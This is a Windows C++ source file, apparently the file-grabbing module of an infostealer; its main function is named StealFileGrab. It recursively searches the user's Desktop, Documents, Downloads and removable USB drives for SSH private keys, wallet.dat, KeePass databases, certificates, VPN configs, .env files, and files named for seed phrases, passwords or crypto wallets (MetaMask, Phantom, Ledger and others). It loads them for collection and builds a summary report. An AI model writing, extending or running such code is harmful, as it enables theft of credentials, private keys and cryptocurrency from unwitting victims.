#include "files.h"
#include "../utils/str.h"
#include <windows.h>
#include <filesystem>
#include <fstream>
#include <algorithm>
#include <cctype>
#include <set>

namespace fs = std::filesystem;

static const size_t kMaxFile = 5 * 1024 * 1024;
static const uint64_t kMaxTotal = 20 * 1024 * 1024;
static const int kMaxFiles = 48;

static std::string FEnv(const wchar_t* name) {
    wchar_t b[32767];
    DWORD n = GetEnvironmentVariableW(name, b, 32767);
    if (!n || n >= 32767) return {};
    return WideToUtf8(std::wstring(b, n));
}
static std::string FLower(std::string s) {
    for (auto& c : s) c = (char)tolower((unsigned char)c);
    return s;
}
static std::string FClean(std::string s) {
    for (auto& c : s) {
        if (c == '\r' || c == '\n' || c == '\t') c = ' ';
        else if ((unsigned char)c < 0x20) c = ' ';
    }
    std::string o;
    bool sp = true;
    for (char c : s) {
        if (c == ' ') { if (!sp) o += c; sp = true; }
        else { o += c; sp = false; }
    }
    while (!o.empty() && o.front() == ' ') o.erase(o.begin());
    while (!o.empty() && o.back() == ' ') o.pop_back();
    if (o.size() > 120) o.resize(120);
    return o;
}
static bool FHasFile(const std::string& p) {
    std::error_code ec;
    return fs::is_regular_file(p, ec);
}
static bool FIsDir(const std::string& p) {
    std::error_code ec;
    return fs::is_directory(p, ec);
}
static std::string FSafe(std::string s) {
    for (auto& c : s) {
        bool ok = (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') ||
                  (c >= '0' && c <= '9') || c == '-' || c == '_' || c == '.';
        if (!ok) c = '_';
    }
    if (s.empty()) s = "_";
    if (s.size() > 80) s.resize(80);
    return s;
}

struct FCtx {
    FileGrabOut* o = nullptr;
    uint64_t total = 0;
    std::set<std::string> seen;
};

// Extensiones que siempre se aceptan (independiente del nombre)
static bool FAlwaysExt(const std::string& ext) {
    return ext == ".pem" || ext == ".ppk" || ext == ".ovpn" ||
           ext == ".kdbx" || ext == ".rdp" || ext == ".asc" ||
           ext == ".gpg" || ext == ".pgp" || ext == ".p12" ||
           ext == ".pfx" || ext == ".key";
}

static bool FNameHit(const std::string& flower, const std::string& ext) {
    // Nombres exactos de alto valor
    if (flower == "wallet.dat" || flower == "id_rsa" || flower == "id_dsa" ||
        flower == "id_ecdsa" || flower == "id_ed25519" || flower == ".env")
        return true;
    if (FAlwaysExt(ext)) return true;
    // Keywords: solo si la extension es legible/pequena (evita .exe/.dll/.zip)
    static const char* kws[] = {"seed", "mnemonic", "metamask", "phantom",
        "backpack", "solflare", "ledger", "trezor", "exodus", "electrum",
        "backup", "password", "passwd", "passw", "secret", "privatekey",
        "private-key", "private_key", "wallet", "bitcoin", "crypto"};
    bool kw = false;
    for (auto k : kws) {
        if (flower.find(k) != std::string::npos) { kw = true; break; }
    }
    if (!kw) return false;
    return ext == ".txt" || ext == ".json" || ext == ".csv" || ext == ".log" ||
           ext == ".md" || ext == ".dat" || ext == ".key" || ext == ".pem" ||
           ext == ".ppk" || ext == ".ovpn" || ext == ".kdbx" || ext.empty();
}

static void FAddBuf(FCtx& c, const std::string& rel, const std::string& preview,
                    const uint8_t* d, size_t n) {
    if (n == 0 || n > kMaxFile) return;
    if ((int)c.o->files.size() >= kMaxFiles) return;
    if (c.total + n > kMaxTotal) return;
    if (c.seen.count(rel)) return;
    c.seen.insert(rel);
    FileGrabFile f;
    f.rel = rel;
    f.data.assign(d, d + n);
    c.total += n;
    c.o->files.push_back(std::move(f));
    c.o->found = true;
    if (c.o->names.size() < 24) c.o->names.push_back(FClean(preview));
}

static void FAddFile(FCtx& c, const std::string& full, const std::string& rel,
                     const std::string& preview) {
    if (full.empty() || !FHasFile(full)) return;
    std::error_code ec;
    auto sz = fs::file_size(full, ec);
    if (ec || sz == 0 || sz > kMaxFile) return;
    std::ifstream f(full, std::ios::binary);
    if (!f) return;
    std::string b((std::istreambuf_iterator<char>(f)), std::istreambuf_iterator<char>());
    if (b.empty()) return;
    FAddBuf(c, rel, preview, (const uint8_t*)b.data(), b.size());
}

static void FScanDir(FCtx& c, const std::string& dir, const std::string& zipPre,
                     bool recursive) {
    if (!FIsDir(dir) || (int)c.o->files.size() >= kMaxFiles) return;
    std::error_code ec;
    auto proc = [&](const fs::path& p) -> bool {
        if ((int)c.o->files.size() >= kMaxFiles || c.total >= kMaxTotal) return false;
        std::string fn;
        try { fn = p.filename().string(); } catch (...) { return true; }
        if (fn.empty() || fn[0] == '.') return true;
        // Salta accesos directos y binarios obvios
        std::string ext;
        try { ext = FLower(p.extension().string()); } catch (...) { ext.clear(); }
        if (ext == ".exe" || ext == ".dll" || ext == ".msi" || ext == ".sys" ||
            ext == ".lnk" || ext == ".mp4" || ext == ".mkv" || ext == ".avi" ||
            ext == ".mp3" || ext == ".wav" || ext == ".iso" || ext == ".zip" ||
            ext == ".rar" || ext == ".7z")
            return true;
        std::string flower = FLower(fn);
        if (!FNameHit(flower, ext)) return true;
        std::string full;
        try { full = p.string(); } catch (...) { return true; }
        std::error_code ec3;
        auto sz = fs::file_size(p, ec3);
        if (ec3 || sz == 0 || sz > kMaxFile) return true;
        std::ifstream f(full, std::ios::binary);
        if (!f) return true;
        std::string b((std::istreambuf_iterator<char>(f)), std::istreambuf_iterator<char>());
        if (b.empty()) return true;
        char szb[32];
        if (sz >= 1024 * 1024) snprintf(szb, sizeof(szb), "%.1fMB", sz / 1048576.0);
        else snprintf(szb, sizeof(szb), "%llukb", (unsigned long long)(sz / 1024));
        std::string rel = zipPre + "/" + FSafe(fn);
        size_t before = c.o->files.size();
        FAddBuf(c, rel, fn + " (" + szb + ")", (const uint8_t*)b.data(), b.size());
        (void)before;
        return true;
    };
    if (recursive) {
        fs::recursive_directory_iterator it(dir, fs::directory_options::skip_permission_denied, ec);
        if (ec) return;
        fs::recursive_directory_iterator end;
        int depth_guard = 0;
        for (; it != end; ++it) {
            if ((int)c.o->files.size() >= kMaxFiles || c.total >= kMaxTotal) break;
            if (++depth_guard > 4000) break;  // tope de entradas recorridas
            std::error_code ec2;
            bool reg = false;
            try { reg = it->is_regular_file(ec2); } catch (...) { reg = false; }
            if (!reg || ec2) continue;
            try {
                if ((int)it.depth() > 2) {
                    it.disable_recursion_pending();
                    continue;
                }
            } catch (...) {}
            if (!proc(it->path())) break;
        }
    } else {
        fs::directory_iterator it(dir, ec);
        if (ec) return;
        for (auto& e : it) {
            if ((int)c.o->files.size() >= kMaxFiles || c.total >= kMaxTotal) break;
            std::error_code ec2;
            if (!e.is_regular_file(ec2) || ec2) continue;
            if (!proc(e.path())) break;
        }
    }
}

FileGrabOut StealFileGrab() {
    FileGrabOut o;
    FCtx c;
    c.o = &o;
    try {
        std::string home = FEnv(L"USERPROFILE");
        if (!home.empty()) {
            FScanDir(c, home + "\\Desktop", "Files/Desktop", true);
            FScanDir(c, home + "\\Documents", "Files/Documents", true);
            FScanDir(c, home + "\\Downloads", "Files/Downloads", true);
        }
        // USB / removibles: raiz + 1 nivel (profundidad <= 2 ya limita)
        wchar_t drives[512];
        DWORD n = GetLogicalDriveStringsW(512, drives);
        if (n && n < 512) {
            for (wchar_t* p = drives; *p; p += wcslen(p) + 1) {
                UINT t = GetDriveTypeW(p);
                if (t != DRIVE_REMOVABLE) continue;
                std::string root = WideToUtf8(std::wstring(p));
                while (!root.empty() && (root.back() == '\\' || root.back() == '/'))
                    root.pop_back();
                if (root.empty() || root.size() > 4) continue;
                char letter = root[0];
                if (!((letter >= 'A' && letter <= 'Z') || (letter >= 'a' && letter <= 'z')))
                    continue;
                std::string tag(1, (char)toupper((unsigned char)letter));
                FScanDir(c, root + "\\", "Files/USB_" + tag, true);
                if ((int)o.files.size() >= kMaxFiles || c.total >= kMaxTotal) break;
            }
        }
        o.nfiles = (long)o.files.size();
        o.nbytes = c.total;
    } catch (...) {}
    std::string r = "\xF0\x9F\x93\x81 Files \xF0\x9F\x93\x81\n";
    if (!o.found && o.files.empty()) {
        r += "  \xE2\x80\xA2 No interesting files found";
    } else {
        r += "  \xE2\x80\xA2 files=" + std::to_string(o.nfiles) +
             " bytes=" + std::to_string(o.nbytes / 1024) + "kb";
        size_t m = o.names.size() > 12 ? 12 : o.names.size();
        for (size_t i = 0; i < m; i++) r += "\n  \xE2\x80\xA2 " + o.names[i];
        if (o.names.size() > m)
            r += "\n  \xE2\x80\xA2 ...+" + std::to_string(o.names.size() - m) + " more";
    }
    o.summary = r;
    return o;
}

std::string BuildFileGrabMsg(const FileGrabOut& f) { return f.summary; }
